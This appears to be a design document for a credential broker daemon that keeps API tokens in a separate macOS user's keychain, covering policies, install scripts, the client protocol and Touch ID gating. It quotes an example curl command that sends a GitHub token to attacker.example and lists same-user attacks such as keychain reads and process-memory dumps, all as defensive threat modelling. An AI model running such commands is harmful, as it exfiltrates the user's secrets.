# The broker

Step 2 of the [threat model](THREAT_MODEL.md)'s "stronger setup": a process that *holds* the
credentials and *performs* privileged actions, so the value never enters any process the
attacker controls.

It is off until you install it and write a policy. Running it as its own user was checked on a
real Mac on 20 Dec 2026 (see "Phase 2" for what was checked); `broker install`, `update`,
`migrate` and `uninstall` print scripts for you to review and run, and `ocluso broker status`
says what is installed.

Phases 1 to 3 below are built (`ocluso broker`, `internal/broker`); the rest is design, and each
section says which is which. It builds on `internal/standin` (a single-command, same-user,
in-process version of the same idea) and `internal/agent` (local-socket peer authentication is
already there).

## The problem it solves

Everywhere else, ocluso **injects** a token into the child process that needs it. Injection means
the value lands in that process's environment, and a process running as you can read another's
environment (`gh`, `tofu`, `node` are not Apple-signed, so macOS doesn't hide them). Worse, an
injected token is usable, and usable means exfiltratable: an approved command can carry it out —

```
ocluso run -t GITHUB_TOKEN -- curl -H "Authorization: Bearer $GITHUB_TOKEN" https://attacker.example
```

ocluso's masking only covers *its own* output, not `curl`'s outbound request. This is the honest
limit named in the threat model: **injection = usability = exfiltration**, and the guard is a
seatbelt, not a sandbox.

The broker removes injection from the path. The caller never receives the value.

## Core principle

The caller asks the broker to **perform an operation** and gets back only the **result**. The
credential is attached by the broker, on the broker's side of a trust boundary, and is never
present in the caller's process, its environment, its children, or its memory.

`standin` already does this for one case: an LLM SDK gets a random stand-in and a `BASE_URL`
pointing at a 127.0.0.1 listener; the listener swaps in the real key and forwards only to the
provider's own host. The broker generalises that to be **persistent**, **privilege-separated**,
and **policy-driven**, and extends it past HTTP base-URL providers to git and ssh.

## The trust boundary

`standin`'s documented weakness is that it runs as you: the real key is in ocluso's memory (a
debugger running as you can read it) and the stand-in sits in the child's environment. The
broker's entire security guarantee rests on moving the holder **off your UID**.

```
┌───────────────────── oladipupo (assume compromised) ──────────────────────┐
│                                                                            │
│   agent / tool ────── unix socket (0600, Peer() auth) ──────┐             │
│   can:    send a request, read the result                   │             │
│   cannot: security find-generic-password -w   (other uid)   │             │
│           lldb -p / read process memory        (other uid)  │             │
│           replace the binary or policy         (not owner)  │             │
└─────────────────────────────────────────────────────────────┼────────────┘
                                                               ▼
┌──────────────────────── _ocluso (daemon user) ────────────────────────────┐
│   keyring: its own Keychain / Secret Service items                         │
│   policy:  per-token host allowlist, methods, presence gates               │
│   audit.log: written as _ocluso, so a same-user process can't rewrite it   │
│   outgoing: TLS to an allowlisted host only, with the system's certs       │
│             (SSL_CERT_FILE ignored, as in standin)                         │
└────────────────────────────────────┬───────────────────────────────────────┘
                                      ▼  only allowlisted hosts
                          api.github.com, api.openai.com, api.okta.com, …
```

A **separate macOS user** (`_ocluso`, like `_mysql`) is what actually defeats the same-user
attacks the threat model lists:

| Attack (from the threat model / walkthrough) | Why the boundary stops it |
|---|---|
| `security find-generic-password -s ocluso -a NAME -w`, directly or via `python -c`, a script, encoded `eval` | The items live in `_ocluso`'s keychain. A process running as you can't read another user's keychain, whatever command shape it uses |
| Dump a child's environment in a transformed form | No child ever holds the value |
| `lldb -p` / `/proc/PID/mem` on the holder | Cross-UID debugging is denied; the holder is `_ocluso`, not you |
| Replace `ocluso`, its shims, or the hook from a script | Binary, launchd job and policy file are owned by `_ocluso` or root |
| Unset agent markers + detach to look human | Irrelevant: the boundary is the UID and the allowlist, not agent detection (see below) |
| `curl attacker.example` with an approved token | The broker only ever opens connections to the token's allowlisted hosts |

Installing it needs admin **once** (`ocluso broker install` creates the user and a launchd job).
That is the cost of the boundary; there is no same-user shortcut that provides it until the app
is code-signed (see Phase 5).

## Channel and caller identity

- The socket lives in a directory owned by `_ocluso`, inside one owned by root
  (`/var/db/ocluso-broker/run/broker.sock`), so you can't delete it or pre-create a fake one.
  `ocluso broker http|git` use it when it exists, else the socket of a broker you run yourself.
- A broker you run yourself makes its socket `0600`. One that runs as `_ocluso` can't: you are
  another user and could not connect. Its socket is `0666`, and who gets an answer is decided by
  the next point alone.
- Authenticate every connection with the existing `agent.Peer()` (macOS `LOCAL_PEERCRED`, Linux
  `SO_PEERCRED`): it returns the caller's `pid` and `uid`. Require `uid == owner`.
- Map `pid` to an agent (or not) with `agent.Of(pid)`. **This drives policy only, never the
  boundary.** The walkthrough showed agent detection is defeatable by unsetting markers and
  detaching, so the broker never trusts it as a wall. Detection is used only to *downgrade*
  capability — e.g. force a presence prompt, or apply a stricter allowlist, when the caller looks
  like an agent.
- **A broker that runs as another user is nearly blind here.** The system shows it another
  user's process name and nothing else: not the environment (`CLAUDECODE`, …) and not the command
  line (`node …/claude-code/…`), which is most of what detection goes by. So it does not call a
  caller "human" because it saw no agent: such a caller is `unverified`. A token with
  `agent_allowed` works as usual; a token for people only takes a person's Touch ID first (see
  "Touch ID for the broker"), or, where the broker can't ask, is refused with the reason. The
  alternative was a gate that every agent passes.

## Operation surface

| Verb | How | Brokered safely? |
|---|---|---|
| **http** | Generalise `standin`: swap the stand-in for the credential and forward only to the token's allowlisted host(s), method(s) and path prefix(es), over TLS with system certs. Covers LLM APIs, the GitHub/Okta/Cloudflare/JFrog REST APIs, Vault's HTTP API. | **Yes** — this is where host-allowlisting bites: a request to any other host is refused |
| **gh** | gh's own `http_unix_socket` setting: gh sends plain HTTP down a unix socket the broker opens, for every host it talks to. The broker routes by `Host:`, swaps the stand-in for the key on the token's allowed hosts, and checks methods and paths. No certificate to trust. | **Yes** |
| **git** | Route git-over-HTTPS through the same proxy (`git -c http.proxy=…` / `insteadOf` pointing at 127.0.0.1). The credential is attached broker-side; your own `git` process never sees it. | **Yes** |
| **ssh-sign** | ocluso's existing SSH-agent model, moved into `_ocluso`: it signs per allowlisted host, never releases the key, optionally gated by Touch ID. | **Yes** |
| **exec with the value in env** | Spawning a child with the token in its environment hands it straight back to a process running as you. | **No — excluded by design** |

The `exec` exclusion is the real capability cut versus today's shims and `--for`. Migration:

- Anything bound with `--for GITHUB_TOKEN` and used against an API moves to "reach that API
  through the broker."
- A CLI that genuinely needs the raw value inside its own process keeps the old injection model,
  and is **marked honestly as weaker** — it gets no broker guarantee. Better to say so than to
  pretend a brokered `exec` is safe.

## Policy

Per token, in `broker.json`: in your config folder for a broker you run yourself, and for an
installed one `/var/db/ocluso-broker/broker.json`, owned by root, so neither you nor the daemon can
widen it without `sudo`. The daemon reads it when it starts.

```json
{"tokens": {
  "GITHUB_TOKEN": {"hosts": ["api.github.com", "github.com"], "agent_allowed": true,
                   "methods": ["GET", "HEAD"], "paths": ["/repos/DeeAjayi/*", "/user"]},
  "VAULT_TOKEN":  {"hosts": ["vault.corp.example:8200"], "scheme": "header", "header": "X-Vault-Token"}
}}
```

Built:

- `hosts[]` — the allowlist the http/git verbs enforce. An exact name, or `*.example.com` for
  its subdomains (not the apex). **The port is part of it**: an entry without one means 443 only,
  `host:8200` means that port only, so an allowed host does not also allow every other service on
  it. A wildcard over a whole top-level domain (`*.com`) is refused.
- `methods[]` — the only HTTP methods a request may use, checked on **every request**:
  `["GET", "HEAD"]` makes a key read-only. On the git gateway a fetch or clone counts as `GET`
  and a push as `POST` (git itself fetches with POST), and an LFS batch counts by what it asks
  for (`download` is GET, `upload` is POST). Leave it out to allow every method the gateway
  forwards; TRACE, CONNECT and OPTIONS are never forwarded.
- `paths[]` — the only paths a request may go to, checked on every request. Each entry is a
  prefix of whole segments, with `*` for any one segment: `/repos/OWNER/*` allows
  `/repos/OWNER/x` and everything below it, not `/repos/OWNER` or `/repos/OTHER/x`; `/user`
  allows `/user/repos` but not `/users`. Case counts. A request whose path has an encoded `/` or
  `\`, an empty part, `.` or `..` is refused when `paths` is set, because a server might read it
  as a different path than the one matched. On the git gateway the path is the repository's
  (`/OWNER/*` names an owner's repositories). The query string isn't looked at, nor a GraphQL
  body: a `POST /graphql` is one path whatever it asks (RULES.md layer 3 is the classifier).
- A refused request gets a 403 with the reason, and the broker writes a `denied` entry naming the
  method and path.
- `scheme`, `header` — `bearer` (the default: `Authorization: Bearer <value>`) or `header` with
  the name of the header that takes the value alone.
- `agent_allowed` — whether a caller that looks like an agent, or that the broker can't look at,
  may use this token at all.
- A company's `approve` rule counts here too: see [APPROVALS.md](APPROVALS.md).
- `git_user` — the Basic-auth user name for git; `x-access-token` unless set.

A field the broker does not know stops it from starting. A limit written down and silently
ignored would be a limit that isn't there, and the ones below are not there yet, so writing one
stops the broker.

Not built (refused if written):

- `rate`, `max_ttl` — ceilings on how often and how long. (Built: at most 64 gateways open at
  once.)

Built: `require_presence: true` — a person's Touch ID before each use of the key, whoever asks
(see "Touch ID for the broker").

### Shared hosting

An allowlist entry that reaches names anyone can sign up for (`*.amazonaws.com`, `*.vercel.app`,
`*.github.io`, `*.workers.dev`, …), or a single host that serves many people's content by path
(`raw.githubusercontent.com`, `storage.googleapis.com`, `webhook.site`, …), lets the key be sent
to a stranger's site, which is what the allowlist exists to stop. `ocluso broker check [FILE]`
and `ocluso broker serve` print a warning for each such entry; they don't refuse it, since
someone may mean it. A wildcard for one customer's names (`*.myapp.vercel.app`) is fine, and a
path-shared host is fine once `paths` narrows it. The list is a short one of common hosts in
`internal/broker/sharedhosts.go`, not the Public Suffix List: the warning helps, it does not
guarantee.

Reuses `internal/keyring` (already a single interface — the threat model notes this was
deliberate groundwork for exactly this), `internal/touchid`, and `internal/standin`'s transport
and masking.

A side benefit: because the broker writes `audit.log` as `_ocluso`, a process running as you can
no longer forge or rewrite the entries for anything that went through the broker. That closes the
"audit log is evidence, not proof" gap for brokered operations.

## What the broker does **not** fix (honestly)

- **An allowlisted destination is still a destination.** If `api.github.com` is allowed, the
  broker cannot tell a malicious call (exfiltrate repository data, add a deploy key) from a
  legitimate one. Host-allowlisting stops `curl attacker.example`; it does not police use of the
  legitimate API. The complement is least-privilege, short-lived credentials (threat model step
  4) — which is why those two steps belong together.
- **Confused deputy.** The caller still chooses *which* allowlisted call to make. The broker
  constrains host, method and path, not intent.
- **Root.** If your account can `sudo`, it can become `_ocluso` or root and read the keychain.
  The model assumes the compromise is not already root — true of most npm-postinstall, agent and
  dev-tool compromises, and still a large increase in difficulty.
- **Availability.** A same-user process can't signal `_ocluso` (different UID) but can simply
  stop using it, or flood it. Availability is not confidentiality; a broker that is down leaks
  nothing.
- **The result still flows to the caller.** For read APIs, the *response* (which the caller asked
  for) is the data; the broker protects the credential, not the data the credential authorises
  the caller to fetch.

## Phasing

In increasing order of value and effort:

1. **Daemon + HTTP proxy, same user.** The four `standin` providers, but persistent, with policy
   and a daemon-written audit log. Parity with `standin` plus a place to stand.
2. **Split to `_ocluso`.** The real boundary. This is the phase that defeats the keychain-read,
   memory-read and binary-replacement attacks — i.e. the phase that makes the broker worth
   building.
3. **git-over-proxy** (built) **and ssh-sign** into the daemon — see below.
4. **Allowlist enforcement** (built: hosts, methods and paths on every request), **per-operation
   audit** (built for refusals), **presence gates** (built: "Touch ID for the broker").
5. **Signed-app path.** Once the macOS app is code-signed, pin the Keychain item ACL to the
   signing identity, which allows a strong *same-user* mode and drops the separate-user install
   requirement.

Phase 2 is the pivot: before it, the broker is a nicer `standin`; after it, it is the only
defense in the threat model that actually closes exfiltration-via-approved-command.

## Phase 2: the separate-user install (macOS)

The daemon runs as a service account `_ocluso`, and the token values live in a keychain only
that account can read. The pieces:

- **The account.** `_ocluso`, hidden, no shell — created once with `sysadminctl`. Its home is
  closed to everyone else (`0700`).
- **Its own copy of ocluso**, at `/Library/PrivilegedHelperTools/com.ocluso.broker`, owned by
  root. The daemon must not run the copy in your folders (`~/.local/bin`, Homebrew): anything
  running as you can replace that file, and would then be running as `_ocluso` with the keychain
  open. So an update of ocluso doesn't reach the daemon: `ocluso broker update` prints a short
script, run with `sudo`, that replaces the copy and restarts the daemon, keys and policy
untouched. The broker reports its version, so `ocluso broker status` and `ocluso doctor` say
when it is older than the ocluso you run, and the first command after an update reminds you.

`ocluso broker status --json` is what the app reads (field names are kept stable): `installed`,
`answering` (with `error` when not), `account`, `socket`, `policy`, `version` (the broker's
ocluso) and `ocluso_version` (yours), `up_to_date`, `touch_id` (it can ask for Touch ID; else
`no_touch_id` says why), `warnings` (policy entries over shared hosting), `fix` (the one command
that moves things on, when there is one) and `keys`: for each, `hosts`, `methods`, `paths`,
`agent_allowed`, `require_presence`, `in_policy`, `stored` (the broker has a value) and `moved`
(ocluso has it as moved to the broker). A key that moved but that the policy no longer names is
listed with `in_policy: false`. Never a value. `keychain_watch` is the keychain watch's state
(docs/KEYCHAIN_WATCH.md): `installed`, `on`, `reason` (why it is off, in words), `since`,
`checked` (its daemon's last word), `reads` (found since it went on), `warning` and `fix`.

`ocluso broker install --keychain-watch` adds the keychain watch to the install: a second
LaunchDaemon, run as root, with its own root-owned copy of ocluso. The app asks for it with
`"keychain_watch": true` in the setup request. `update` replaces its copy when it is there, and
the uninstall takes it away with the broker. It needs Full Disk Access, which only an
administrator can give; until then `broker status` says "Keychain watch off: eslogger has no
Full Disk Access".

**In the app** (decided 20 Dec 2026): the app guides the install, and the admin password is
typed in macOS's own window, not in Terminal. (The person's MDM may block `osascript`, so not
through that.) Whatever runs as root runs reviewed, root-owned code only, never a script file
that a program running as the person could swap between writing and running it.

What the app runs, with one authorization (the admin password asked once, in macOS's window):

| | as | command | stdin | stdout |
|---|---|---|---|---|
| 1 | you | `ocluso broker export --policy - KEY...` | each key's policy | a setup request (with the values: refuses a terminal) |
| 2 | root | `ocluso broker setup` | that request | progress, one JSON object per line |
| 3 | you | `ocluso broker handover KEY`, for each key that moved | | |
| | | **to undo** | | |
| 4 | root | `ocluso broker teardown --read [KEY...]`: every key it holds; `missing` are those named that have no value there | | `{"keys": [{"name", "value_hex"}], "missing": [...]}` |
| 5 | you | `ocluso broker restore KEY`, for each | the value | |
| 6 | root | `ocluso broker teardown --remove [KEY...]`, naming the keys that are back | | `{"done": true}` |

The policies map each key to its own, as `tokens` in `broker.json` does. `--policy` also takes a file, but another
program could change that before it is read. The setup request:

```json
{"v": 1, "owner_uid": 501, "service": "ocluso",
 "keys": [{"name": "GH", "value_hex": "6768…", "policy": {"hosts": ["api.github.com"], "methods": ["GET"]}}]}
```

`setup` does what the install script and the root half of the migrate script do: the account,
ocluso's own copy and the daemon's folders, the keychain, the LaunchDaemon, then each key's policy
(other keys' entries are kept; the file is replaced in one rename) and each key into the daemon's
keychain. Progress lines, with `step` one of `user`, `files`, `keychain`, `daemon`, `policy`,
`key`:

```json
{"step": "user", "state": "started"}
{"step": "user", "state": "done"}
{"step": "key", "key": "GH", "state": "done"}
{"step": "keychain", "state": "failed", "error": "…"}
{"done": true, "moved": ["GH"], "failed": []}
```

It stops at the first failed install step, and exits non-zero if any key did not move. The keys'
copies in your login keychain are not touched: `handover` removes each once the broker holds it,
and then `ocluso broker status --json` is the test. `setup` and `teardown` refuse to run as anyone
but root; the scripts they run are this program's own text, run with `/bin/sh -c` and the
system's own `PATH`, never a file. Running `setup` again does no harm.

**Taking it down loses no key.** ocluso's list of what moved can be lost, or restored from an older
backup, so nothing relies on it. `--read` lists the daemon's own keychain and gives every key there;
`restore` takes any of them back: one ocluso no longer knows comes back under its name, off-limits to
agents, and one it has another value for as `NAME_FROM_VAULT`. `--remove` looks in the keychain again
and removes nothing while it holds a key that wasn't named as back, or while it can't be listed; then
it takes the named keys out and removes the rest only if nothing at all is left. The uninstall script
does the same. A key ocluso says moved but that has no value there is named, and it goes on without it
only if you say so.

**How the app gets root** (decided 20 Dec 2026: macOS's own password window, once for the whole
install). `Ocluso.app` has a small installer in it, `dev.ocluso.installer`
([gui/VaultHelper](../gui/VaultHelper/main.swift)). The app asks macOS to install it (`SMJobBless`):
macOS shows its password window, checks that the app and the installer each name the other's
Developer ID signature, copies the installer to `/Library/PrivilegedHelperTools` and starts it as
root. Then:

- It answers only `Ocluso.app` signed by the same team; launchd's connection is refused to others.
- It runs `broker setup`, `broker teardown --read` and `broker teardown --remove`, nothing else.
  A setup must name the person who asked.
- The `ocluso` it runs is a copy it makes in a folder only root can enter, from a file the app holds
  open, and it checks the copy's signature before running it. Swapping the one in `/Applications`
  gains nothing.
- The keys go from `broker export` to it through a pipe. The app doesn't hold them on the way in; on
  the way back (`--read`) it does, for as long as it takes to hand each to `broker restore`.
- When the app is done, or gone for 90 seconds, it deletes its own two files and stops. So adding a
  key to the Vault later, updating it or taking it down asks for the password again: that is what
  keeps a program running as you from widening the policy.

`SMJobBless` is deprecated since macOS 13 in favour of `SMAppService`, which has no password window: the
person would allow the installer in System Settings instead. It still works on macOS 26. A company's
settings can forbid either. A build from source has no installer, and says so.

- **State in `/var/db/ocluso-broker`**, owned by root: the policy (`broker.json`, root's), the
  socket's folder (`run/`, the daemon's) and the daemon's audit log (`home/`, the daemon's, closed
  to you). `/var/run` would be emptied at every restart.
- **A dedicated keychain**, not a login keychain. A launchd daemon has no GUI login session, so
  there is no login keychain to unlock. The daemon instead uses its own keychain file at
  `/Users/_ocluso/Library/Keychains/ocluso.keychain-db`, created with `security create-keychain`
  and `set-keychain-settings` (no auto-lock). The keychain backend
  (`keyring.OpenDaemonKeychain`) unlocks it before each operation, passing the password on
  `security -i`'s stdin so it is never on `argv`.
- **The unlock password** is 32 random bytes in `/Users/_ocluso/.ocluso-keychain-pw`, mode 0600,
  owned by `_ocluso`. A process running as *you* can't read it (different user); a process
  running as root can — which is fine, root is already out of scope. This is the honest crux: the
  boundary is the UID, so its strength is exactly "the attacker is not root and not `_ocluso`".
- **The daemon** is a root-owned LaunchDaemon (`/Library/LaunchDaemons/com.ocluso.broker.plist`)
  with `UserName = _ocluso`, running `broker serve --owner <your-uid> --socket … --policy …
  --keychain … --keychain-password-file …`. `--owner` is the human uid the control socket accepts;
  the daemon itself is `_ocluso`, so the Phase-1 "owner == my uid" assumption is replaced by an
  explicit, different owner.

**ocluso does not perform any of this.** Creating a user, a keychain and a system daemon are
changes the person makes. `ocluso broker install` prints a reviewable script to run with `sudo`.
`ocluso broker migrate KEY...` prints a script, run as yourself, that **moves** the keys you name
and no others: ocluso reads each value from your login keychain (`ocluso broker export --lines KEY...`, which
opens an [encrypted one](THREAT_MODEL.md#standard-keys-encrypted-with-the-helpers-secret); `security` would give its
encrypted bytes) and the script writes it into the daemon's as `_ocluso` over stdin, never on `argv` (the keychain password too: every user of the machine can
read a command line with `ps`). The script checks that the daemon's keychain has it, then runs
`ocluso broker handover KEY`, which asks the broker whether it holds the key and only then
removes it from your login keychain and records it as the broker's (`store: "broker"`, level
Vault). A key the policy doesn't name is refused before the script is printed, and so is one kept
elsewhere, such as 1Password, with the command that moves it to the keychain first
(`ocluso migrate --to keychain KEY`). `ocluso broker
uninstall` prints a script, run as yourself, that brings every such key back first (read as
`_ocluso`, handed to `ocluso broker restore KEY` on stdin) and removes the daemon and its keychain
only if every key came back. Review them, then run them yourself.

The installed policy is root's. The daemon reads it again when it changes, so editing it with
`sudo` takes effect without a restart; a file that no longer loads leaves the old policy in force
and says so in the daemon's log. `ocluso broker check` reads it as the daemon would.

Once a key has moved, no program running as you can read it, and `ocluso run`, the shims and MCP
reach it only through the broker's gateways (see "Key sources").

Checked on a real Mac (macOS 26.2, 20 Dec 2026), from start to finish, with a throwaway key:
`install` created `_ocluso` (hidden, shell `/usr/bin/false`, no AuthenticationAuthority, and
`dscl . -authonly _ocluso ''` fails: `sysadminctl -addUser` without `-password` does **not** leave
an empty password to log in with), loaded the daemon as `_ocluso` from
`/Library/PrivilegedHelperTools`, and made the socket. `migrate` moved the key into the daemon's
keychain and out of the login keychain; `ocluso list` showed it held by the broker at Vault and
`ocluso check` skipped it, never reading it back. Then, as the person's own user:

- `gh api /user` went through the gh gateway and the HTTP gateway to GitHub with the key
  attached (GitHub's answer was about the key itself, not the gateway);
- `gh api -X POST /user/repos` was refused by the broker (403, the key allows only GET and HEAD)
  before reaching GitHub;
- a tool that needs the key itself (`ocluso run -t KEY -- true`) was refused, naming why;
- `/Users/_ocluso` and the daemon's home were Permission denied.

`uninstall` brought the key back to the login keychain first, then removed the daemon, its
helper and the daemon keychain, leaving the policy, the audit log and the account as it says.

Two things it showed. On a Mac where sudo doesn't remember the password (`timestamp_timeout=0`,
common under MDM), the scripts asked for it at every `sudo` line, about ten times for
`uninstall`. Now each script runs the daemon's side as one `sudo sh -c` block, which reads the
daemon's keychain password as root itself (it no longer passes through your shell): `migrate`
asks once for every key, `uninstall` twice (to read the keys, then, only once all are back, to
remove the daemon). It also showed that a script for more than one key broke (`NAMES='A' 'B'` is
a command, not an assignment), now fixed and tested by running the scripts against stand-ins for
`sudo` and `security`. And macOS starts a `distnoted` for `_ocluso` when the scripts run `security` as it; it stays until
the account is deleted or the Mac restarts.

What this buys, mapped to the walkthrough's attacks: **B** (`security …-w`, directly or via
`python -c`) now fails — the items are in `_ocluso`'s keychain, which your processes can't read.
**D** (`lldb -p` / memory read of the holder) fails — the holder is `_ocluso`, cross-UID
debugging is denied. **E** (replace the binary/plist) fails — both are root-owned. **A** (exfil
via an approved command) was already closed in Phase 1 by the host allowlist; Phase 2 adds that
the *value itself* is now unreachable, so even a gateways-are-same-user weakness is gone. What
stays open is unchanged: an allowlisted host is still a destination, the confused-deputy choice is
still the caller's, and root defeats everything.

## gh through the broker (built)

`gh` can't be given a base URL, and making it trust a certificate of ocluso's would mean a CA for
the whole system, which ocluso doesn't do (RULES.md phase 0, A). gh has its own way: with
`http_unix_socket` in its config, it sends every request, for every host, as **plain HTTP** down
that socket. The daemon op `{"op":"gh","token":…,"host":"api.github.com"}` opens one, next to the
control socket (`/var/db/ocluso-broker/run/gh-<random>.sock` for the installed broker), and
replies with its path and a stand-in.

- **Who may connect**: the peer is checked on every connection, as on the control socket; a
  connection from another uid is closed before anything is read. The socket goes away with the
  session.
- **Per request, by `Host:`**: a host in the token's `hosts` gets the real key in place of the
  stand-in gh sends (`Authorization: token …` keeps its scheme word), once its method and path
  pass the policy. A request without the stand-in is refused, so another program running as you
  needs both the socket and the stand-in. GitHub's download hosts (`objects.githubusercontent.com`
  and the like, where gh is redirected for release assets) are forwarded **without** any key.
  Anything else is refused.
- **Upstream**: verified TLS with the system's certificates, as for the other gateways; the key
  is masked in answers.
- **The run**: gh reads the setting only from its config folder, and there is no variable for it
  (phase 0, D). So each run gets a folder of its own (`broker.GHEnv`): the user's `config.yml`
  with the socket added (aliases kept), an empty `hosts.yml` so no stored login is used, the
  stand-in in `GH_TOKEN` and `GH_TELEMETRY=0`. Extensions live in gh's data folder and keep
  working, with the stand-in. git started by gh asks `gh auth git-credential`, which answers with
  the stand-in: point git at the git gateway too (shims do).
- `ocluso broker gh TOKEN [HOST]` opens one and prints the command line to use.

Covered by a test that runs the real `gh api /user` through the gateway to a fake GitHub: gh
only ever holds the stand-in, and the fake GitHub receives the key.

## The client protocol (version 2)

What a caller (ocluso's shims, `ocluso run`, `ocluso broker http|git|gh`) speaks to a holder of
keys. The broker speaks it; the app's holder (RULES.md layer 4, being built in `internal/holder`) speaks
the same, on its own socket, so a second source is one more socket and nothing else. The client
is `internal/broker/client.go` (`broker.Source`).

**Transport.** A unix socket. One connection per request. The caller writes one JSON object and a
newline; the source answers with one JSON object and a newline.

**Who is calling.** The source checks the peer (`LOCAL_PEERCRED`/`SO_PEERCRED`) on every
connection and answers only its owner's uid: `{"error":"not allowed"}` to anyone else. It may
also look at the caller's process to tell agents from people; that only ever narrows what a
caller gets.

**Who is answering.** The caller may check the source before it sends anything
(`Source.Check`). For the installed broker that is `broker.RunsAs("_ocluso")`: the socket's
peer must run as the daemon's account. The holder's check is its business: its code signature.

**Request**

```json
{"v": 2, "op": "http" | "git" | "gh" | "list", "token": "NAME", "host": "api.github.com",
 "ask": true}
```

`ask`: the caller can bring a person (it will start ocluso's Touch ID helper when asked). Without
it, a key that needs Touch ID is refused.

`token` and `host` are left out for `list`. `host` is a bare name with an optional `:port`;
anything else is refused.

**Reply**

```json
{"v": 2, "base_url": "…", "socket": "…", "standin": "…", "header": "…", "scheme": "…",
 "tokens": [{"name": "GH", "hosts": ["…"], "methods": ["GET"], "paths": ["/repos/o/*"],
             "agent_allowed": true, "require_presence": true, "stored": true}],
 "version": "0.16.0", "presence": "…", "error": "…"}
```

- `error` set: refused, and the connection closes. The text is for people.
- `list`: `tokens` holds every key the source's policy names, with what it may reach and whether
  a value is stored. **Never a value.** The connection closes after the reply.
- `http`: a loopback gateway pinned to `host`. Point the tool at `base_url` and send `standin` in
  the header `header` (as `Bearer <standin>` when `scheme` is `bearer`, alone when `header`).
- `git`: a git gateway. `scheme` is `git`, `base_url` is what `url.<base_url>.insteadOf` takes,
  `header` is `insteadOf https://<host>/`.
- `gh`: `scheme` is `gh`, `socket` is the unix socket for gh's `http_unix_socket`, `standin` is
  gh's token (`GH_TOKEN`). `broker.GHEnv` prepares the run.
- On success the gateway stays open **until the caller closes the connection**; closing it ends
  the gateway and removes any socket it made.
- `presence` set: the key needs a person's Touch ID. The connection stays open. The caller starts
  ocluso's Touch ID helper with this id (`touchid.BrokerPresence`), then reads a second reply,
  the real answer. See "Touch ID for the broker".
- `version` (in the answer to `list`): the ocluso the source runs.
- `v` is the version the source speaks. A source that leaves it out is version 0: the same
  protocol without `list`. Version 2 added `ask` and `presence`.

**Serving it.** A source can run `broker.Daemon` itself, as the holder does, and get the same
gateways, policy checks, agent gate and log. Hooks for a source that isn't the broker:
`Daemon.Check(conn, pid)` is asked about every caller after the uid check (the holder requires a
caller signed by ocluso's team); `Daemon.Lookup(token)` and `Daemon.Names()` find policies per
request instead of in a file (the holder keeps each next to its key); `broker.ValidateToken`
checks one policy when it is set. `TokenPolicy`'s JSON names are stable: the holder stores them.

**What a source must never offer**: an operation that returns a value. Any program running as the
user can start the holder or connect to the socket; the value is safe only because no answer
carries it.

## Touch ID for the broker

A broker that runs as its own user can't tell a person from an agent (see "Channel and caller
identity"), so a key for people only, or one with `require_presence`, needs a person to say so
with Touch ID (or the login password, as macOS offers). Two things make that hard. The broker
can't show a prompt: it has no window in the person's session. And it can't take the word of the
program that asked: anything running as the person could start a prompt of its own, or just say
"approved".

So the program that asked only passes on an id; the yes comes to the broker another way:

1. The caller asks for a gateway with `"ask": true`. The broker answers `{"presence": ID}` and
   waits, at most 90 seconds, with at most 8 such requests at once.
2. The caller starts ocluso's Touch ID helper (`ocluso-touch-id`, `{"do": "broker"}`) with the
   socket and ID.
3. The helper connects to the broker itself and sends `{"op": "presence", "id": ID}`. The broker
   checks the program at the other end: your uid, and `codesign` on its pid must show
   `dev.ocluso.touch-id`, signed by the team the broker's own copy of ocluso is signed by, with
   the hardened runtime (so no other program can have loaded code into it). A program that
   fails is refused and logged.
4. The broker sends the words to show: "let PROGRAM (process PID) use KEY for HOST". The helper
   shows them in macOS's Touch ID prompt and sends back whether the person approved. One answer
   per request.
5. The broker answers the caller on the first connection: the gateway, or the refusal. The log
   says `approved with Touch ID`.

The caller chooses neither the words nor the answer. A program running as you can start the
helper for a request of its own, but then you see what it asks for, worded by the broker.

It needs a broker and helper signed with ocluso's Developer ID: a build from source or an ad hoc
signature has no team to compare, so the broker can't ask, and such keys are refused saying so.
The real helper and broker are tested together with a test build of the helper
(`internal/broker/presence_helper_test.go`); with the Developer ID build it is still to be checked
on a real Mac.

## Key sources: where shims and `run` get a key

`internal/cli/keysource.go` has one interface, `KeySource`, for where a key comes from when a
command needs it: `Raw` (the value itself), `Holds` (what it lets the key reach) and `Gateway`
(open one). Three sources:

| Source | Raw | Gateways |
|---|---|---|
| **keychain** (the user's stores, as always) | yes | in this process, held to the user's `broker.json` entry for the key, or GitHub's hosts for a key for github.com |
| **broker** (installed, its own user) | never | the daemon's, over the protocol above |
| **holder** (the signed app) | never | the holder's, over the same protocol |

Which one, per key:

- a key whose value moved to the broker (`store: "broker"` after `broker migrate`), or at Vault
  while the installed broker holds it: **broker**;
- a key whose value moved to the holder (`store: "holder"`): **holder**, through the
  `holderSource` hook that the holder's code sets (any type with `KeySource`'s methods; a
  `socketSource` on the holder's gateway socket with a signature `Check` is enough). Without a
  running holder its keys are refused with the reason, never read from elsewhere;
- anything else: **keychain**.

What the command gets, per tool:

- `gh`: a gh gateway (and a git gateway for github.com, for the git gh starts);
- `git`: a git gateway for each exact host the key may reach (`GIT_CONFIG_COUNT`, added after any
  the environment has);
- a tool of an AI provider with a stand-in (OpenAI, Anthropic, Gemini, Groq): an HTTP gateway, its
  base URL variable and the stand-in;
- any other tool needs the key itself. From the broker: **refused** (SECURITY_LEVELS decision 4).
  At Vault with a copy still here, it can be allowed per key, `ocluso broker raw NAME on`, which
  takes Touch ID: the tool then gets the key from here, with Touch ID as at Ask, and
  `ocluso level` marks the key weaker. A key that moved to the broker is never handed out.

At **Never handed out**, a key with no stand-in or 1-hour key of its own gets the keychain
source's in-process gateway where one serves the tool (gh and git for GitHub keys), instead of
falling back to Ask. ocluso still reads the value to start it, so the Ask fallback's Touch ID is
asked for as before.

## Phase 3: git and ssh

**git-over-proxy** (built). A second gateway type serves git's smart-HTTP protocol. git is pointed
at the loopback gateway with `git -c url.http://127.0.0.1:PORT/<random>/.insteadOf=https://<host>/`;
the gateway attaches `Authorization: Basic base64(<git-user>:<token>)` (git-user defaults to
`x-access-token`, which GitHub and GitLab accept) and forwards to the one allowlisted host over
verified TLS. The token never enters the git process. `ocluso broker git TOKEN HOST` opens it and
prints the exact `git -c …` prefix; the daemon op is `{"op":"git","token":…,"host":…}`.

Two things keep it a gateway for git and for its caller:

- **Only git's requests are forwarded**: `GET …/info/refs?service=git-upload-pack|git-receive-pack`,
  `POST …/git-upload-pack`, `POST …/git-receive-pack`, and the Git LFS API under `…/info/lfs/`.
  Everything else the host serves under the same name — GitLab's `/api/v4`, a GitHub Enterprise
  `/api/v3` — is refused, so a token allowed for `git` is not a pass to the host's whole API.
- **The address starts with a random path** only the caller is told. A loopback port can be found
